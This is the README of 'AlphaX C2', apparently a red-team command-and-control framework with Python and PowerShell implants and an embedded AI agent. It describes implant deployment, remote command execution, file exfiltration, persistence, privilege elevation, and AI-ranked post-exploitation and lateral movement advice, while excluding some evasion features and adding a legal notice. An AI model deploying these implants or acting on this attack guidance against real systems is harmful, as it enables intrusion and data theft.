# AlphaX C2

Portable, AI-augmented Command & Control framework for **authorized
penetration testing**. Lightweight, self-contained, deployable from Python
scripts (or a single PyInstaller binary — see Portability). Ships with an
embedded AI agent for ranked decision support, payload advice, log triage,
and lateral pathing.

> **Legal notice:** This software is for use ONLY against systems you own or
> are explicitly authorized to test. Unauthorized use against any system,
> network, or device is illegal and unethical. The operator is solely
> responsible for compliance with all applicable laws and engagement rules.
> This framework is provided as-is, without warranty.

---

## Screenshots

| | | |
|---|---|---|
| ![Operator Web UI](docs/screenshots/01-operator-dashboard.png) | ![Task execution](docs/screenshots/verification/02-task-exec.png) | ![AI support](docs/screenshots/verification/03-ai-support.png) |
| Operator Web UI with a live implant | `cmd_exec` issued — `rc: 0`, stdout captured | AI decision support |

*Full install → run → troubleshoot walkthrough in the
[verification report](docs/VERIFICATION.md).*

---

## Architecture

```
                    ┌─────────────────────────────────────────────────┐
                    │                  OPERATOR                        │
                    │  tools/operator_cli.py   webui (FastAPI+uvicorn) │
                    │        │   ▲                  │    ▲ 127.0.0.1:8444
                    └────────┼───┼──────────────────┼────┼─────────────┘
                             │   │ SQLite (storage/alphax.db)
                    ┌────────▼───┴──────────────────▼────┐
                    │            C2 SERVER (aiohttp)      │  https://:8443
                    │  mTLS · JWT · AES-256-GCM           │
                    │  /beacon /tasks /results /download  │
                    │  /upload /ws (tunnel) /retirement   │
                    │  SOCKS5 pivot 127.0.0.1:1080        │
                    │  Structured JSON logs → SIEM (opt)  │
                    │  AI engine thread (heuristic + LLM) │
                    └───────▲──────────────┬──────────────┘
                            │ mTLS+WSS     │ HTTPS beacons
                ┌───────────┴──────┐  ┌────┴──────────────┐
                │ Python implant   │  │ PowerShell implant │
                │ (implants/py)    │  │ (implants/ps)      │
                │ + bash bootstrap │  │ (Windows lateral)  │
                └──────────────────┘  └───────────────────┘
```

**Transport choice:** the beacon plane uses `aiohttp` (asyncio) because it is
the only Python stack that cleanly exposes the per-connection mTLS client
certificate (`request.transport.ssl_object.getpeercert()`), which beacon
authentication requires; uvicorn's ASGI loop does not expose peer certs. The
operator/admin HTTP layer (Web UI) runs on **uvicorn + asyncio (FastAPI)** per
the spec, on a separate loopback port.

## Directory layout

```
server/        beacon server (config, crypto, db, certs, api, ws, socks5)
implants/py/   single-file Python implant + task modules/
implants/ps/   PowerShell implant (Windows lateral)
implants/sh/   Linux quick-deploy bootstrap
implants/cs/   C#/.NET slot (intentionally not shipped — see below)
ai_agent/      embedded AI: engine thread, recommender, prompt templates
webui/         operator Web UI (FastAPI + uvicorn, inline HTML/JS/CSS)
tools/         gen_certs.py · operator_cli.py · export_json.py
config/        server.json · implant.json
storage/       SQLite DB, exfil drops, exports
logs/          rotating JSON logs
tests/         end-to-end smoke test
```

## Quickstart

```bash
cd ~/Desktop/"AlphaX C2"
python3 -m venv venv
venv/bin/pip install -r requirements.txt

# 1. First run: generates seed + PKI (CA, server cert, client cert)
venv/bin/python server/main.py --config config/server.json --gen-certs

# 2. Create a named implant identity
venv/bin/python tools/gen_certs.py --client winbox-01

# 3. Point config/implant.json at it (seed, client cert/key paths)

# 4. Start the server (AI engine auto-starts)
venv/bin/python server/main.py --config config/server.json

# 5. Deploy an implant on a target
venv/bin/python implants/py/python_implant.py --config config/implant.json
# or: implants/sh/implant.sh                    (linux quick deploy)
# or: implants/ps/powershell_implant.ps1 -Server https://C2:8443 \
#        -ClientCert client.pfx -CaCert ca.pem -Seed <SEED>   (windows)

# 6. Operate
venv/bin/python tools/operator_cli.py ls
venv/bin/python tools/operator_cli.py issue <id> cmd_exec --args '{"command":"id"}'
venv/bin/python tools/operator_cli.py results --implant <id>

# 7. Web UI (separate admin port, loopback)
venv/bin/python webui/app.py        # -> http://127.0.0.1:8444
```

## Protocol

- **Transport:** HTTPS with mutual TLS. Every connection needs a client cert
  signed by the generated CA; the client cert **CN is the implant identity**.
- **Body:** `{jwt, nonce, ct}` — AES-256-GCM ciphertext (AAD = request path).
  The PowerShell implant speaks plaintext-JSON-over-mTLS (no body crypto).
- **Auth:** HS256 JWT, ~120s TTL, **rotated on every response**. `sub` must
  equal the cert CN.
- **Endpoints:** `POST /beacon` (check-in + task pull), `POST /tasks`,
  `POST /results`, `POST /download` (chunked exfil), `POST /upload` (chunked
  delivery), `GET /ws` (persistent tunnel for SOCKS), `GET /retirement`
  (signed kill file), `GET /health`.
- **Beaconing:** base interval from server, jittered ±50% per implant
  (1s–24h clamp).

## Tasks

| type | args | notes |
|------|------|-------|
| `cmd_exec` | command, timeout | stdout/stderr/rc capture |
| `run_script` | script, lang (python/powershell/shell) | |
| `file_download` | path | chunked exfil → `storage/exfil/<id>/` |
| `file_upload` | source_path (server), dest_path | chunked delivery |
| `screenshot` | — | Pillow / ImageMagick / scrot backends |
| `persistence` | action, method (cron/systemd/launchd/registry), command | |
| `elevate` | method=sudo, password, command | |
| `self_destruct` | — | removes persistence + own file, exits |
| `keylog`, `load_assembly` | — | **excluded** — return explicit error |

## AI agent

Runs as a daemon thread; consumes `ai_requests` from the shared SQLite queue,
writes ranked `ai_recommendations`. Kinds: `payload` (payload/obfuscation
advice), `rank` (post-exploitation next steps), `triage` (log anomaly
detection), `lateral` (Dijkstra over a risk-weighted graph; BFS for hop
shortest), `chat` (natural-language Q&A). Optional augmentation via any
OpenAI-compatible endpoint (`llm_url` in config, e.g. llama.cpp serving
Phi-3-mini) — fully offline-capable without it.

```bash
venv/bin/python tools/operator_cli.py ai rank --payload '{"privilege":"root","os":"linux"}'
venv/bin/python tools/operator_cli.py ai-status
```

## Web UI (`http://127.0.0.1:8444`)

Real-time implant heartbeats (green/yellow/red by 3× beacon interval), task
builder with OS-context autocomplete, task console, AI chat panel, and a kill
switch. Single-page, inline JS/CSS, zero external dependencies.

## Kill switch

- **Broadcast:** `POST /api/kill` (Web UI) or queue `self_destruct` tasks —
  executed on each implant's next beacon.
- **Retirement file:** `operator_cli.py retire --reason "engagement end"`
  publishes an HMAC-signed file served at `/retirement`; implants verify the
  signature (HMAC-SHA256 with the seed-derived secret) and self-destruct.
  `operator_cli.py unretire` revokes it.

## Hardening

- **Logging sanitization:** RFC1918/loopback IPs and dotted hostnames are
  scrubbed from log lines (`scrub_logs: true`).
- **Credentials at rest:** AES-256-GCM encrypted with the Argon2id master key
  derived from the server seed; `operator_cli.py creds --reveal` to decrypt.
- **Secrets:** protect `config/server.json` (seed) and the client keys; the
  seed decrypts everything and signs retirement files.
- **Docker:** `docker compose up --build` — Alpine + Python 3.13 image
  (beacon 8443, UI on 127.0.0.1:8444, volumes for storage/logs/certs).
- **Single binary:** `pip install pyinstaller && pyinstaller --onefile
  --hidden-import aiohttp server/main.py` — no Python runtime on the target
  (server side). Implants are already single-file Python.
- **SIEM:** point `siem_url` (HTTP) or `siem_syslog` (host, port) at your
  collector; structured JSON events ship in the background.

## Explicitly excluded capabilities

The following requested items are **deliberately not implemented** and return
explicit errors or documented placeholders, because they are malware-grade
defense-evasion / surveillance primitives that turn a testing framework into
malware:

- AMSI patching, ETW patching, direct syscalls (Hell's Gate / Halos Gate)
- Keylogging
- In-memory C# assembly loading (`load_assembly`) — `implants/cs/` documents
  the contract if a licensed engagement truly requires a loader
- DGA / domain fronting (implant config carries the operator-provided C2 URL)
- Autonomous evasion sleep on sandbox detection (sandbox indicators are
  collected as *telemetry* only)

Sandbox/VM indicators, uptime, and privilege are still reported to the
operator and AI agent for legitimate engagement decisions.

## Tests

```bash
venv/bin/python -m compileall server ai_agent webui tools implants/py
bash tests/smoke_test.sh     # full local loop: PKI → beacon → cmd → exfil → AI → SOCKS
```

Verification report (clean-clone install, live loopback beacon + `cmd_exec`,
screenshots, smoke-test fix, troubleshooting, update):
[docs/VERIFICATION.md](docs/VERIFICATION.md).

## Data export

`tools/export_json.py` dumps implants, tasks, transfers, credentials, and AI
recommendations to JSON for ingestion by Mythic, AdaptixC2, Covenant, or
BloodHound-style tooling.
